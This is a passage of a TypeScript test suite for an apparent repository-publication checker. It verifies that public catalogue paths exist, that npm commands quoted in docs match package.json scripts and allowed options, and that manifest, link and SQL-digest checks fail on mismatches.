    const pathsUsedByFencedRestore = [
      "config/managed-restore/hosted-supabase-v1.json",
      "scripts/fixtures/managed-restore/adopter-path.sql",
      "scripts/fixtures/managed-restore/auth-schema-owner.sql",
      "scripts/fixtures/managed-restore/bootstrap-default-acl.sql",
      "scripts/fixtures/managed-restore/bypass-drift.sql",
      "scripts/fixtures/managed-restore/clients.mjs",
      "scripts/fixtures/managed-restore/cloudsql-grantor.sql",
      "scripts/fixtures/managed-restore/cloudsql-trgm-owner.sql",
      "scripts/fixtures/managed-restore/composite-type.sql",
      "scripts/fixtures/managed-restore/constraint-trigger.sql",
      "scripts/fixtures/managed-restore/definition-after-snapshot.sql",
      "scripts/fixtures/managed-restore/delta.json",
      "scripts/fixtures/managed-restore/dynamic-sql.sql",
      "scripts/fixtures/managed-restore/excluded-default.sql",
      "scripts/fixtures/managed-restore/excluded-setting.sql",
      "scripts/fixtures/managed-restore/fence.sql",
      "scripts/fixtures/managed-restore/fenced.sql",
      "scripts/fixtures/managed-restore/globals-drift.sql",
      "scripts/fixtures/managed-restore/kill-after-grant.mjs",
      "scripts/fixtures/managed-restore/lane.mjs",
      "scripts/fixtures/managed-restore/legacy-search-path.sql",
      "scripts/fixtures/managed-restore/lost-column-grant.sql",
      "scripts/fixtures/managed-restore/lost-edge.sql",
      "scripts/fixtures/managed-restore/missing-schema.json",
      "scripts/fixtures/managed-restore/name-column-table.sql",
      "scripts/fixtures/managed-restore/predefined-edge.sql",
      "scripts/fixtures/managed-restore/private-bypass.sql",
      "scripts/fixtures/managed-restore/profile.json",
      "scripts/fixtures/managed-restore/provider-attributes.sql",
      "scripts/fixtures/managed-restore/provider-grantee.sql",
      "scripts/fixtures/managed-restore/provider-owner.sql",
      "scripts/fixtures/managed-restore/reset-sequence.sql",
      "scripts/fixtures/managed-restore/role-map.json",
      "scripts/fixtures/managed-restore/routine-settings.sql",
      "scripts/fixtures/managed-restore/same-cluster.sql",
      "scripts/fixtures/managed-restore/setting-reader.sql",
      "scripts/fixtures/managed-restore/unknown-trigger.sql",
      "scripts/fixtures/managed-restore/unlisted-role.sql",
      "scripts/fixtures/managed-restore/upsert-routine.sql",
      "scripts/fixtures/managed-restore/view-options.sql",
      "scripts/fixtures/managed-restore/write-after-f5.sql",
      "scripts/managed-restore-authority.mjs",
      "scripts/managed-restore-catalog.mjs",
      "scripts/managed-restore-input.mjs",
      "scripts/managed-restore-pg.mjs",
      "scripts/managed-restore-stream.mjs",
      "scripts/managed-restore-target.mjs",
      "scripts/managed-restore.mjs",
    ];
    const { publicPaths } = parsePublicPublicationCatalog(catalogue);
    const materialized = new Set([
      ...materializedOutputPaths(ROOT, "config/managed-restore"),
      ...materializedOutputPaths(ROOT, "scripts/fixtures/managed-restore"),
      ...readdirSync(join(ROOT, "scripts"), { withFileTypes: true })
        .filter((entry) => entry.isFile() && entry.name.startsWith("managed-restore"))
        .map((entry) => "scripts/" + entry.name),
    ]);
    for (const path of pathsUsedByFencedRestore) {
      expect(materialized.has(path), path).toBe(true);
      expect(publicPaths).toContainEqual({ path, class: "public-output" });
    }
  }, 30_000);

  it("refuses a duplicate JSON key in a publication catalogue entry", () => {
    const { contents } = createPublicPublicationCatalog([{ path: "README.md", class: "entrypoint" }], []);
    const duplicate = contents.replace('"path": "README.md"', '"path": false, "path": "README.md"');
    expect(() => parsePublicPublicationCatalog(duplicate)).toThrow(
      `${PUBLICATION_CATALOG_PATH}: duplicate JSON key "path" at $["publicPaths"][0]["path"]`,
    );
  });
  it("binds every public command name and value to the materialized manifest", () => {
    const root = mkdtempSync(join(tmpdir(), "materialized-commands-"));
    const paths = [...new Set([".github/PUBLICATION_COMPLETENESS.md", ".github/workflows/published-tree-ci.yml", "CONTRIBUTING.md", "README.md", "packages/core/README.md", "packages/core/src/index.ts", "config/openlup-policy-registry.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort();
    const catalogue = createPublicPublicationCatalog(paths.map((path) => ({ path, class: "public-output" })), []);
    try {
      for (const path of paths) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), path === "config/openlup-policy-registry.json" ? JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }) : "public\n"); }
      writePackageManifests(root);
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow(); const missingRunbook = ["/docs/missing-private", "runbook.md"].join("-"); writeFileSync(join(root, "README.md"), `const runbook = "${missingRunbook}";\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/runtime runbook reference is absent/); const missingHook = [".agents/ho", "oks/missing-hook.sh"].join(""); writeFileSync(join(root, "README.md"), `const hook = "${missingHook}";\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/runtime support reference is absent/); const privateProvenance = ["Production runs ", "measured on 2026-01-01"].join(""); writeFileSync(join(root, "README.md"), privateProvenance); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/private schedule provenance/); writeFileSync(join(root, "README.md"), "public\n");
      writeFileSync(join(root, "README.md"), "Run `npm run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/README\.md: npm command is absent from package\.json: ci/); writeFileSync(join(root, "README.md"), "public\n"); writeFileSync(join(root, "CONTRIBUTING.md"), "Run `npm run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/CONTRIBUTING\.md: npm command is absent from package\.json: ci/); writeFileSync(join(root, "CONTRIBUTING.md"), "public\n"); for (const command of ["npm run-script ci", "npm --silent run ci", "npm run --silent ci", "npm rum ci", "npm urn ci"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/PUBLICATION_COMPLETENESS\.md: npm command is absent from package\.json: ci/); } for (const command of ["npm start", "npm --silent start"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/PUBLICATION_COMPLETENESS\.md: npm command is absent from package\.json: start/); } for (const command of ["npm --workspace=@openlup/core run test", "npm --workspace @openlup/core run test", "npm -w packages/core run test", "npm run --workspace=@openlup/core test", "npm run test --workspace=@openlup/core", "npm --workspaces run test", "npm --workspaces=true run test", "npm -ws=true run test"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/packages\/core\/package\.json: test/); } for (const command of ["npm --workspace=@openlup/core run ci", "npm --workspace packages/core run ci", "npm -w @openlup/core run ci", "npm run --workspace=packages/core ci", "npm --workspace=@openlup/core --workspace=packages/core run ci", "npm run ci --workspace=packages/core", "npm --workspaces run ci", "npm --workspaces=true run ci", "npm -ws=true run ci", "npm --workspaces=false run test", "npm -ws=false run test", "npm --workspaces --include-workspace-root run build"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow(); } for (const command of ["npm --workspaces --include-workspace-root run ci", "npm run ci --workspaces --include-workspace-root", "npm --workspaces=false run ci", "npm -ws=false run ci"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/package\.json: ci/); } writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --workspace=missing run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/workspace selector is unknown or ambiguous/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --workspaces --workspace=@openlup/core run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/cannot combine/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --workspaces=maybe run test`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unsupported npm workspaces mode/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --workspaces=true --workspaces=false run test`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/workspace mode is contradictory/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --workspaces=false --workspace=@openlup/core run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/disabled npm workspaces cannot combine/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "public\n"); writeFileSync(join(root, "packages/core/README.md"), "Run `npm run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow(); writeFileSync(join(root, "packages/core/README.md"), "public\n"); writeFileSync(join(root, "README.md"), "Run `npm run missing-public-command`.\n");
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/npm command is absent/);
      writeFileSync(join(root, "README.md"), "Run `scripts/missing-public-command.ts` or `./tool verify`.\n");
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/inline-code repository path is missing/);
      writeFileSync(join(root, "README.md"), "public\n"); writeFileSync(join(root, "packages/core/README.md"), "`./src/index.js` `src/index.js` `../../scripts/oss-published-tree-check.ts` `.github/PUBLICATION_COMPLETENESS.md`\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow(); for (const missing of ["src/missing.js", "../../../outside.md"]) { writeFileSync(join(root, "packages/core/README.md"), `\`${missing}\`\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/inline-code repository path is missing/); } writeFileSync(join(root, "packages/core/README.md"), "public\n");
      const manifest = JSON.parse(readFileSync(join(root, "package.json"), "utf8")); manifest.scripts.build = "true"; writeFileSync(join(root, "package.json"), JSON.stringify(manifest));
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/packageCommands differ/);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  // The slash is escaped deliberately inside a Markdown command fixture.
  // eslint-disable-next-line no-useless-escape
  it("binds npm prefix and refuses unmodeled package context", () => { const root = mkdtempSync(join(tmpdir(), "materialized-prefix-")); const paths = [...new Set([".github/PUBLICATION_COMPLETENESS.md", ".github/workflows/published-tree-ci.yml", "CONTRIBUTING.md", "README.md", "packages/core/README.md", "config/openlup-policy-registry.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort(); const catalogue = createPublicPublicationCatalog(paths.map((path) => ({ path, class: "public-output" })), []); try { for (const path of paths) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), path === "config/openlup-policy-registry.json" ? JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }) : "public\n"); } writePackageManifests(root); for (const command of ["npm --prefix=packages/core run test", "npm --prefix packages/core run test", "npm -C packages/core run test", "npm run --prefix packages/core test", "npm run test --prefix packages/core"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/packages\/core\/package\.json: test/); } for (const command of ["npm --prefix=packages/core run ci", "npm --prefix packages/core run ci", "npm -C packages/core run ci", "npm --prefix . run test"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow(); } for (const command of ["npm --prefix ../private run test", "npm --prefix /tmp run test"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/normalized repository-local package path/); } writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --prefix packages/missing run test`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/no exact public package manifest/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --prefix packages/core --prefix . run test`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/prefix selection is contradictory/); writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm --prefix packages/core --workspace @openlup\/core run ci`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/prefix and workspace package contexts cannot be combined/); for (const command of ["npm --global run test", "npm -g run test", "npm --location=global run test", "npm --location global run test", "npm --userconfig=/tmp/npmrc run test", "npm --userconfig /tmp/npmrc run test"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unmodeled npm option/); } writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), "Run `npm_config_prefix=packages/core npm run test`.\n"); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/environment configuration/); } finally { rmSync(root, { recursive: true, force: true }); } });
  it("models valued npm options without swallowing the runner", () => { const root = mkdtempSync(join(tmpdir(), "materialized-valued-options-")); const paths = [...new Set([".github/PUBLICATION_COMPLETENESS.md", ".github/workflows/published-tree-ci.yml", "CONTRIBUTING.md", "README.md", "packages/core/README.md", "config/openlup-policy-registry.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort(); const catalogue = createPublicPublicationCatalog(paths.map((path) => ({ path, class: "public-output" })), []); try { for (const path of paths) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), path === "config/openlup-policy-registry.json" ? JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }) : "public\n"); } writePackageManifests(root); for (const command of ["npm --loglevel silent run test", "npm --loglevel=silent run test", "npm run --loglevel silent test", "npm run test --loglevel silent", "npm --color false run test", "npm --color=false run test", "npm run test -- --prefix packages/core", 'npm run test -- "--prefix" packages/core']) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow(); } for (const command of ["npm --loglevel silent run ci", "npm --color false run ci"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/package\.json: ci/); } for (const command of ["npm --loglevel loud run test", "npm --color maybe run test"]) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/missing or unsupported value/); } for (const command of ['npm run "ci"', 'npm --loglevel "silent" run ci', 'npm "--userconfig=/tmp/does-not-exist" run ci', 'npm --prefix="packages/core" run test']) { writeFileSync(join(root, ".github/PUBLICATION_COMPLETENESS.md"), `Run \`${command}\`.\n`); expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unsupported shell quoting/); } } finally { rmSync(root, { recursive: true, force: true }); } });
  it("distinguishes JSON value delimiters from shell quotes in npm commands", () => {
    const root = mkdtempSync(join(tmpdir(), "materialized-fragment-quotes-"));
    const paths = [...new Set([".github/PUBLICATION_COMPLETENESS.md", ".github/workflows/published-tree-ci.yml", "CONTRIBUTING.md", "README.md", "packages/core/README.md", "config/openlup-policy-registry.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort(); const catalogue = createPublicPublicationCatalog(paths.map((path) => ({ path, class: "public-output" })), []);
    try {
      for (const path of paths) {
        mkdirSync(dirname(join(root, path)), { recursive: true });
        writeFileSync(join(root, path), path === "config/openlup-policy-registry.json"
          ? JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] })
          : "public\n");
      }
      writePackageManifests(root);
      const doc = join(root, "CONTRIBUTING.md");
      for (const command of ['npm r"un" ci', 'npm --user"config" /tmp/does-not-exist run ci', 'npm run test"']) {
        writeFileSync(doc, `Run \`${command}\`.\n`);
        expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unsupported shell quoting/);
      }
      const client = { buildCommand: "npm run build", outputDirectory: "dist" };
      for (const json of [JSON.stringify(client, null, 2), JSON.stringify({ buildCommand: client.buildCommand })]) {
        writeFileSync(doc, `\`\`\`json\n${json}\n\`\`\`\n`);
        expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).not.toThrow();
      }
      for (const json of [
        '  "buildCommand": "npm run "ci"",',
        ...['npm r"un" ci', 'npm "test"', 'npm --prefix="packages/core" run test'].map((buildCommand) => JSON.stringify({ buildCommand })),
      ]) {
        writeFileSync(doc, `\`\`\`json\n${json}\n\`\`\`\n`);
        expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unsupported shell quoting/);
      }
      writeFileSync(doc, '{"buildCommand":"npm run build --global"}\n');
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unmodeled npm option/);
      writeFileSync(doc, '{"buildCommand":"npm run missing-public-command"}\n');
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/npm command is absent/);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("refuses every undeclared package execution-surface mutation", () => {
    const root = mkdtempSync(join(tmpdir(), "materialized-package-surfaces-"));
    const paths = [...new Set([".github/workflows/published-tree-ci.yml", "CONTRIBUTING.md", "README.md", "config/openlup-policy-registry.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort();
    const catalogue = createPublicPublicationCatalog(paths.map((path) => ({ path, class: "public-output" })), []);
    try {
      for (const path of paths) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), path === "config/openlup-policy-registry.json" ? JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }) : "public\n"); }
      const reset = () => writePackageManifests(root);
      reset();
      for (const mutate of [
        (manifest: { scripts: Record<string, string>; bin?: Record<string, string> }) => { manifest.scripts.postinstall = "node scripts/oss-published-tree-check.ts"; },
        (manifest: { scripts: Record<string, string>; bin?: Record<string, string> }) => { manifest.scripts.test = "node scripts/run-vitest.mjs run scripts"; },
        (manifest: { scripts: Record<string, string>; bin?: Record<string, string> }) => { manifest.bin = { openlup: "scripts/oss-published-tree-check.ts" }; },
      ]) {
        const manifest = JSON.parse(readFileSync(join(root, "package.json"), "utf8")); mutate(manifest); writeFileSync(join(root, "package.json"), JSON.stringify(manifest));
        expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/scripts\/bin execution surface|packageCommands differ/);
        reset();
      }
      const extra = "packages/undeclared/package.json"; mkdirSync(dirname(join(root, extra)), { recursive: true }); writeFileSync(join(root, extra), "{}");
      const extraPaths = [...paths, extra].sort();
      const extraCatalogue = createPublicPublicationCatalog(extraPaths.map((path) => ({ path, class: "public-output" })), []);
      expect(() => assertMaterializedPublicationCatalog(root, extraCatalogue.contents, extraPaths)).toThrow(/package manifest inventory/);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("refuses a bland 100644 argv mutator outside the closed public entrypoints", () => {
    const root = mkdtempSync(join(tmpdir(), "materialized-entrypoint-"));
    const path = "scripts/neutral-helper.ts";
    const paths = [...new Set(["README.md", "config/openlup-policy-registry.json", path, ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort();
    const catalogue = createPublicPublicationCatalog(paths.map((item) => ({ path: item, class: "public-output" })), []);
    try {
      for (const item of paths) { mkdirSync(dirname(join(root, item)), { recursive: true }); writeFileSync(join(root, item), item === "config/openlup-policy-registry.json" ? JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }) : "public\n"); }
      writePackageManifests(root);
      writeFileSync(join(root, path), "const execute = process.argv.includes('--execute');\n");
      expect(PUBLIC_EXECUTION_ENTRYPOINTS).not.toContain(path);
      expect(() => assertMaterializedPublicationCatalog(root, catalogue.contents, paths)).toThrow(/unregistered direct execution entrypoint/);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });
});

describe("the public-only policy check", () => {
  it("reads only the public registry, catalogue, and public paths they name", () => {
    const root = mkdtempSync(join(tmpdir(), "published-policy-"));
    try {
      mkdirSync(join(root, "config"), { recursive: true });
      mkdirSync(join(root, "docs", "platform"), { recursive: true });
      writeFileSync(join(root, "README.md"), "# Public source\n");
      writeFileSync(join(root, "docs", "platform", "README.md"), "[Guide](AGENT_GUIDE.md)\n[Directory](../../docs/platform/)\n");
      writeFileSync(join(root, "docs", "platform", "AGENT_GUIDE.md"), "# Guide\n");
      mkdirSync(join(root, "docs", "platform", "adopter-kit"), { recursive: true });
      writeFileSync(join(root, "docs", "platform", "adopter-kit", "dependabot.template.yml"), 'groups:\n  openlup:\n    patterns:\n      - "@openlup/*"\n');
      for (const path of PUBLIC_EXECUTION_ENTRYPOINTS) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), "public\n"); }
      writePackageManifests(root);
      writeFileSync(join(root, "config", "openlup-policy-registry.json"), JSON.stringify({
        schemaVersion: 1,
        activePaths: ["README.md"],
        contracts: [{ id: "entrypoint", owners: ["README.md"] }],
      }));
      const zero = `sha256-${"0".repeat(64)}`;
      writeFileSync(join(root, "config/openlup-source-release-contract.json"), createSourceReleaseContract({ inventoryDigest: zero, classDigest: zero, packageDigest: zero, rootLockDigest: zero, coreLockDigest: zero, migrationManifestDigest: zero, databaseTypesDigest: zero, policyRegistryDigest: zero, publicationCatalogDigest: zero }).contents);
      const snapshotInputs = ["package-lock.json", "packages/core/package-lock.json", "config/platform-migration-manifest.json", "src/integrations/supabase/types.ts"];
      for (const path of snapshotInputs) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), "{}\n"); }
      const policyPaths = [...new Set([...snapshotInputs, "config/openlup-source-release-contract.json", "README.md", "config/openlup-policy-registry.json", "config/openlup-publication-catalog.json", "docs/platform/README.md", "docs/platform/AGENT_GUIDE.md", "docs/platform/adopter-kit/dependabot.template.yml", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS])].sort();
      writeFileSync(join(root, "config", "openlup-publication-catalog.json"), createPublicPublicationCatalog(policyPaths.map((path) => ({ path, class: "public-output" })), [{
          id: "example-withheld",
          status: "withheld",
          reason: "No public invocation is registered.",
          withheldPaths: ["scripts/example-withheld-guard.ts"],
          withheldCommands: ["guard:example-withheld"],
        }]).contents);
      execFileSync("git", ["init", "-q"], { cwd: root });
      execFileSync("git", ["add", "."], { cwd: root });
      mkdirSync(join(root, "node_modules"));
      writeFileSync(join(root, "node_modules", "installed.txt"), "untracked dependency\n"); writeFileSync(join(root, "node_modules", "private.md"), "untracked output\n"); writeFileSync(join(root, "config", "private-deployment.json"), "untracked output\n");
      const lines: string[] = [];
      expect(policyVerdict(root, (line) => lines.push(line))).toBe(true);
      expect(lines.join("\n")).toContain("public policy paths: 1");
      writeFileSync(join(root, "docs", "platform", "README.md"), "[untracked](../../node_modules/private.md)\n");
      expect(() => policyVerdict(root, () => undefined)).toThrow(/local Markdown link is missing/);
      writeFileSync(join(root, "docs", "platform", "README.md"), "`config/private-deployment.json`\n`server/adapters/<provider>/`\n`DOMAIN_ARCHITECTURE.md`\n");
      expect(() => policyVerdict(root, () => undefined)).toThrow(/inline-code repository path is missing config\/private-deployment\.json/);
      writeFileSync(join(root, "docs", "platform", "README.md"), "`server/adapters/<provider>/`\n`DOMAIN_ARCHITECTURE.md`\n");
      expect(policyVerdict(root, () => undefined)).toBe(true);
      writeFileSync(join(root, "docs", "platform", "README.md"), "[Guide](AGENT_GUIDE.md)\n");
      writeFileSync(join(root, "package.json"), JSON.stringify({ scripts: { ...Object.fromEntries(PUBLIC_PACKAGE_COMMANDS.map(({ name, command }) => [name, command])), "guard:example-withheld": "node scripts/example-withheld-guard.ts" } }));
      expect(() => policyVerdict(root, () => undefined)).toThrow(/packageCommands differ/);
      writeFileSync(join(root, "package.json"), JSON.stringify({ scripts: Object.fromEntries(PUBLIC_PACKAGE_COMMANDS.map(({ name, command }) => [name, command])) }));
      const forbiddenCoordinate = ["https://github.com/example", "app"].join("/"); const falseReliabilityClaim = ["An adopter conformance", "test"].join(" ");
      writeFileSync(join(root, "README.md"), `${forbiddenCoordinate}\n`);
      expect(() => policyVerdict(root, () => undefined)).toThrow(/prohibited private coordinate/);
      writeFileSync(join(root, "README.md"), "# Public source\n"); writeFileSync(join(root, "docs", "platform", "AGENT_GUIDE.md"), `${falseReliabilityClaim} cross-checks every declared signal.\n`); expect(() => policyVerdict(root, () => undefined)).toThrow(/unapproved adopter-owned materialized state/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});

describe("the combined --self-check mode", () => {
  it("runs shared tree checks once and enforces both policy and inventory failures", () => {
    const root = mkdtempSync(join(tmpdir(), "published-self-check-"));
    const digest = (contents: string) => `sha256-${createHash("sha256").update(contents).digest("hex")}`;
    try {
      const policy = `${JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }, null, 2)}\n`;
      const baselinePath = "db/platform/migrations/00000000000000_platform_baseline.sql", baseline = "CREATE TABLE example(id integer);\n";
      const paths = [...new Set([
        baselinePath, "README.md", "docs/platform/README.md", "docs/platform/AGENT_GUIDE.md",
        "docs/platform/adopter-kit/dependabot.template.yml", "config/openlup-policy-registry.json",
        "config/openlup-publication-catalog.json", "config/openlup-source-release-contract.json",
        "config/platform-migration-manifest.json", "src/integrations/supabase/types.ts",
        "package-lock.json", "packages/core/package-lock.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS,
      ])].sort();
      const catalogue = createPublicPublicationCatalog(paths.filter((path) => !isManifestPinnedSqlArea(path)).map((path) => ({ path, class: "public-output" })), []).contents;
      const manifest = publicRootManifest();
      const lock = "{}\n";
      const migration = JSON.stringify({ schemaVersion: 1, baseline: { file: baselinePath, sha256: digest(baseline).slice(7) }, forward: [], objectInventorySha256: digest("objects").slice(7) });
      const types = "export type Database = Record<string, any>;\n";
      const contract = createSourceReleaseContract({
        inventoryDigest: publicPublicationCatalogDigests(catalogue).inventoryDigest,
        classDigest: digest(JSON.stringify(paths)),
        packageDigest: digest(manifest),
        rootLockDigest: digest(lock),
        coreLockDigest: digest(lock),
        migrationManifestDigest: digest(migration),
        databaseTypesDigest: digest(types),
        policyRegistryDigest: digest(policy),
        publicationCatalogDigest: digest(catalogue),
      }).contents;
      const files = new Map([
        ["README.md", "# Public\n"],
        ["docs/platform/README.md", "[Guide](AGENT_GUIDE.md)\n"],
        ["docs/platform/AGENT_GUIDE.md", "# Guide\n"],
        ["docs/platform/adopter-kit/dependabot.template.yml", 'groups:\n  openlup:\n    patterns:\n      - "@openlup/*"\n'],
        ["package-lock.json", lock],
        ["packages/core/package-lock.json", lock],
        ["config/platform-migration-manifest.json", migration],
        ["src/integrations/supabase/types.ts", types],
        ["config/openlup-policy-registry.json", policy],
        ["config/openlup-publication-catalog.json", catalogue],
        ["config/openlup-source-release-contract.json", contract],
      ]);
      for (const [path, contents] of files) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), contents); }
      mkdirSync(dirname(join(root, baselinePath)), { recursive: true }); writeFileSync(join(root, baselinePath), baseline);
      for (const path of PUBLIC_EXECUTION_ENTRYPOINTS) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), "public\n"); }
      writePackageManifests(root);
      execFileSync("git", ["init", "-q"], { cwd: root });
      execFileSync("git", ["add", "."], { cwd: root });

      // Passes and executes shared snapshot check only once.
      const lines: string[] = [];
      expect(selfCheckVerdict(root, (line) => lines.push(line))).toBe(true);
      expect(lines.filter((line) => line.includes("computed bindings ok"))).toHaveLength(1);
      expect(lines.join("\n")).toContain("public policy paths: 1");
      expect(lines.join("\n")).toContain(`tracked public paths: ${paths.length}`);

      // Enforces policy failures (absolute path, broken markdown link).
      writeFileSync(join(root, "docs/platform/README.md"), "See /Users/someone/project\n");
      expect(() => selfCheckVerdict(root, () => undefined)).toThrow(/local filesystem path/);
      writeFileSync(join(root, "docs/platform/README.md"), "[missing](NONEXISTENT.md)\n");
      expect(() => selfCheckVerdict(root, () => undefined)).toThrow(/local Markdown link is missing/);
      writeFileSync(join(root, "docs/platform/README.md"), "[Guide](AGENT_GUIDE.md)\n");

      // Enforces manifest-pinned SQL digest refusal and inventory failures (unresolved #imports seam).
      writeFileSync(join(root, baselinePath), `${baseline}SELECT 1;\n`);
      expect(() => selfCheckVerdict(root, () => undefined)).toThrow("SHA-256 mismatch");
      writeFileSync(join(root, baselinePath), baseline);

      const manifestWithConditional = JSON.parse(readFileSync(join(root, "package.json"), "utf8")) as Record<string, unknown>;
      manifestWithConditional.imports = { "#seam": { default: "./src/a.ts" } };
      writeFileSync(join(root, "package.json"), JSON.stringify(manifestWithConditional));
